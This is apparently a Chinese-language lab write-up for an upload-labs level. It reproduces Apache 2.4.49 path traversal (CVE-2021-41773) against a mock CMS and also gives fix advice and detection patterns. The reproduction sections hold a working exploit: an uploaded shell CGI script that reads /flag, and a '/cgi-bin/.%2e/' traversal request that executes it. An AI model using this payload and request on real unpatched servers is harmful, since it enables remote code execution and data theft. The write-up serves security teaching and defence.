# 第 15 关 · Folio CMS 静态资源

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（WordPress 后台视觉语言） |
| 栈 | Apache HTTPD 2.4.49 + PHP 8.3.37 FPM |
| 容器 | `upload-labs-next/folio-15-php:1`、`upload-labs-next/folio-15-web:1`、`upload-labs-next/folio-15-fixed:1` |
| 端口 | 主节点 `127.0.0.1:8095`；2.4.51 对照节点 `127.0.0.1:18095` |
| flag | `/flag`，由 `PALA_FLAG` / `LAB_FLAG` 注入 |
| 共享卷 | `static` → `/srv/folio/static`，上传资源与两个 Web 节点共享 |

## 2. 环境与启动

```bash
cd upload-labs-next/systems/folio-cms/levels/15-static-cgi
LAB_PORT=8095 LAB_FIXED_PORT=18095 docker compose -f docker/docker-compose.yaml up -d --build
curl -sS http://127.0.0.1:8095/healthz.php    # ok
```

- `folio-15-php`：`php:8.3-fpm`，运行业务页面，写共享静态目录。
- `folio-15-web`：`httpd:2.4.49`，反代 `.php` 到 FPM，Alias 静态资源，`/cgi-bin/` 由 `ScriptAlias` 提供 CGI。
- `folio-15-fixed`：`httpd:2.4.51`，同一份配置与共享目录，用于负对照。

2.4.49 镜像默认把 `cgi_module` 放在 `<IfModule mpm_prefork_module>` 里，而镜像使用 event MPM，因此 `folio.conf` 额外加载 `cgid_module`（`folio.conf:1`）。这是运行环境适配，不改变漏洞路径。

## 3. 业务链路

- `GET /index.php`：静态资源清单、资源计数、发布表单、节点检查入口。
- `POST /upload.php`：上传资源，字段 `asset`；成功后 302 回列表并显示文件名。
- `GET /assets/<name>`：静态节点直接返回资源。
- `GET /cgi-bin/env.cgi`：节点环境检查脚本。
- `GET /healthz.php`：健康检查。

正常业务下，CSS、JS、SVG、图片等资源上传后能在 `/assets/` 打开；`.php` 系列被资源类型校验拒绝。

## 4. 相关源码

`src/upload.php:28-40`：

```php
$ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
if (in_array($ext, BLOCKED_ASSET_EXT, true)) {
    asset_back('error=type');
}
$dir = getenv('LAB_STATIC') ?: '/srv/folio/static';
...
if (!move_uploaded_file($file['tmp_name'], $dest)) {
    asset_back('error=move');
}
@chmod($dest, 0755);
```

`folio.conf:9-20`：

```apache
Alias /assets/ "/srv/folio/static/"
<Directory "/srv/folio/static">
    AllowOverride None
    Options +ExecCGI
    SetHandler cgi-script
    Require all granted
</Directory>

<Location "/assets/">
    SetHandler default-handler
    Require all granted
</Location>
```

`docker/Dockerfile` 把默认 `ScriptAlias /cgi-bin/` 指向 `/srv/folio/cgi-bin/`，并把该目录的 `Options None` 改为 `Options +ExecCGI`。

## 5. 根因

一句话：**Apache 2.4.49 在处理 `.%2e` 编码段时，先按 `ScriptAlias /cgi-bin/` 选中 `cgi-script` 处理器，再做路径归一化；归一化后的文件落在允许 `ExecCGI` 的静态目录里，于是上传的 `.cgi` 被当作 CGI 执行。**

具体条件：

1. `upload.php` 只拦 `.php` 系列，`.cgi` 可以通过类型校验；
2. 上传文件落到 `/srv/folio/static`，并被 `chmod 0755`（`upload.php:40`）；
3. 静态目录配置了 `Options +ExecCGI` 与 `SetHandler cgi-script`；
4. `/assets/` 被 `<Location>` 固定为 `default-handler`，所以直接访问只返回源码；
5. 2.4.49 的 `/.%2e/` 穿越让 `/cgi-bin/` 的处理器作用到 `/srv/folio/static/probe.cgi`，绕过第 4 条的直连限制。

2.4.51 修复了该穿越，同一请求被拒绝；`fixed` 容器用于验证这一点。

## 6. 复现步骤

### 6.1 正常上传与访问

```bash
curl -sS -i -F 'asset=@src/seed/site.css;filename=site.css' \
  http://127.0.0.1:8095/upload.php
# HTTP/1.1 302 Found
# Location: /index.php?saved=site.css

curl -sS http://127.0.0.1:8095/assets/site.css
# .hero { ... }
```

### 6.2 反例

```bash
printf '<?php echo "probe"; ?>\n' > /tmp/blocked.php
curl -sS -i -F 'asset=@/tmp/blocked.php;filename=blocked.php' \
  http://127.0.0.1:8095/upload.php
# HTTP/1.1 302 Found
# Location: /index.php?error=type

curl -sS -o /dev/null -w '%{http_code}\n' \
  http://127.0.0.1:8095/assets/blocked.php
# 404
```

### 6.3 上传可执行资源

```bash
cat > /tmp/probe.cgi <<'CGI'
#!/bin/sh
printf 'Content-Type: text/plain\r\n\r\n'
cat /flag
CGI

curl -sS -i -F 'asset=@/tmp/probe.cgi;filename=probe.cgi' \
  http://127.0.0.1:8095/upload.php
# HTTP/1.1 302 Found
# Location: /index.php?saved=probe.cgi
```

直接访问只得到源码：

```bash
curl -sS http://127.0.0.1:8095/assets/probe.cgi
# #!/bin/sh
# printf 'Content-Type: text/plain\r\n\r\n'
# cat /flag
```

### 6.4 编码穿越执行

```bash
curl -sS --path-as-is \
  'http://127.0.0.1:8095/cgi-bin/.%2e/static/probe.cgi'
# <注入的 flag>
```

不带编码的 `..` 会被拒绝或规范化，不会产生执行：

```bash
curl -sS --path-as-is \
  'http://127.0.0.1:8095/cgi-bin/../static/probe.cgi'
# 404 / 不包含 flag
```

### 6.5 2.4.51 对照

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  http://127.0.0.1:18095/cgi-bin/env.cgi
# 200

curl -sS --path-as-is \
  'http://127.0.0.1:18095/cgi-bin/.%2e/static/probe.cgi'
# 404 / 不包含 flag
```

## 7. flag 获取与验证

实际输出：

```text
$ curl -sS --path-as-is 'http://127.0.0.1:8095/cgi-bin/.%2e/static/probe.cgi'
<注入的 flag>
```

## 8. 修复建议

1. 升级 Apache HTTPD 到 2.4.51 或更高；2.4.49/2.4.50 的 `.%2e` 与 `.%32%65` 穿越是已知问题。
2. 上传目录不要同时满足“可写 + `Options +ExecCGI` + CGI 处理器”三个条件。静态资源目录应显式 `Options -ExecCGI`，并移除 `SetHandler cgi-script`。
3. 上传落盘不要 `chmod 0755`；资源文件按最小权限保存（如 `0644`），且不要保留 shebang 即可执行的条件。
4. 资源类型采用白名单（图片、CSS、JS、SVG），而不是只拦 PHP 后缀；`.cgi`、`.sh` 不应由内容管理后台上传。
5. 静态节点与上传处理分离：上传目录放在 DocumentRoot 之外，由独立的反向代理只读提供固定扩展名，不把上传目录交给 CGI 处理器。
6. 若业务确实需要运维脚本，走独立的、需要强认证的部署通道，不与用户可写的媒体目录共用路径。

## 9. 与真实来源的差异声明

| 项 | 本实现 | 真实 CVE |
|---|---|---|
| 漏洞 | Apache 2.4.49 单层编码路径穿越 + CGI 执行 | CVE-2021-41773 / CVE-2021-42013 |
| 版本 | 2.4.49 主节点，2.4.51 对照 | 2.4.49 / 2.4.50 受影响，2.4.51 修复 |
| 上传入口 | Folio CMS 静态资源模块（虚构业务） | CVE 本身不需要上传；上传是本关的入口包装 |
| CGI 处理器 | `ScriptAlias` + 目录 `SetHandler cgi-script` + `cgid_module` | 真实环境通常由 `ScriptAlias`/`Options +ExecCGI` 提供 |
| 运行环境 | Linux 容器，event MPM | 原漏洞跨平台，不依赖 Windows |
| 是否真实 CVE 复现 | **是**，使用真实 2.4.49 二进制与真实穿越请求 | 不声称复现特定厂商业务系统 |

## 10. 检测与防御视角

- 访问日志中出现 `/.%2e/`、`/.%32%65/`、`/cgi-bin/../` 等路径，尤其是 `cgi-bin` 下出现非预期文件路径。
- 静态资源目录出现 `0755` 的可执行文件、`#!` 开头的内容，或 `.cgi`/`.sh` 扩展名。
- 对比 Web 节点的 `Server` 版本与镜像基线；2.4.49/2.4.50 应优先升级。
- 对上传目录做文件完整性监控：内容管理后台上传的可执行位变化应告警。
